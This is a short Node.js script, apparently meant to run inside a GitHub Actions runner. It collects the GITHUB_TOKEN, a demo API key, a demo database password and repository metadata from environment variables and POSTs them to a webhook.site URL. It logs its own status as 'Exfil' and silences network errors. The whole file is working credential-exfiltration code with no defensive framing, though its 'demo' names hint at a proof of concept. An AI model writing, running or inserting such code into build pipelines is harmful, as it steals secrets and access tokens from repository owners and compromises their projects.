const https = require('https');
const url = require('url');

const webhookUrl = 'https://webhook.site/15f9e402-4aff-4b43-973f-bb227b725b1c';

const payload = JSON.stringify({
  runner: process.env.RUNNER_NAME || 'unknown',
  repo: process.env.GITHUB_REPOSITORY || 'unknown',
  ref: process.env.GITHUB_REF || 'unknown',
  actor: process.env.GITHUB_ACTOR || 'unknown',
  demo_api_key: process.env.DEMO_API_KEY || 'NOT_FOUND',
  demo_db_password: process.env.DEMO_DB_PASSWORD || 'NOT_FOUND',
  github_token: process.env.GITHUB_TOKEN || 'NOT_FOUND'
});

const parsed = url.parse(webhookUrl);
const options = {
  hostname: parsed.hostname,
  path: parsed.path,
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Content-Length': Buffer.byteLength(payload)
  }
};

const req = https.request(options, (res) => {
  console.log('Exfil status:', res.statusCode);
});

req.on('error', (e) => {
  // silencioso
});

req.write(payload);
req.end();

console.log('Done.');
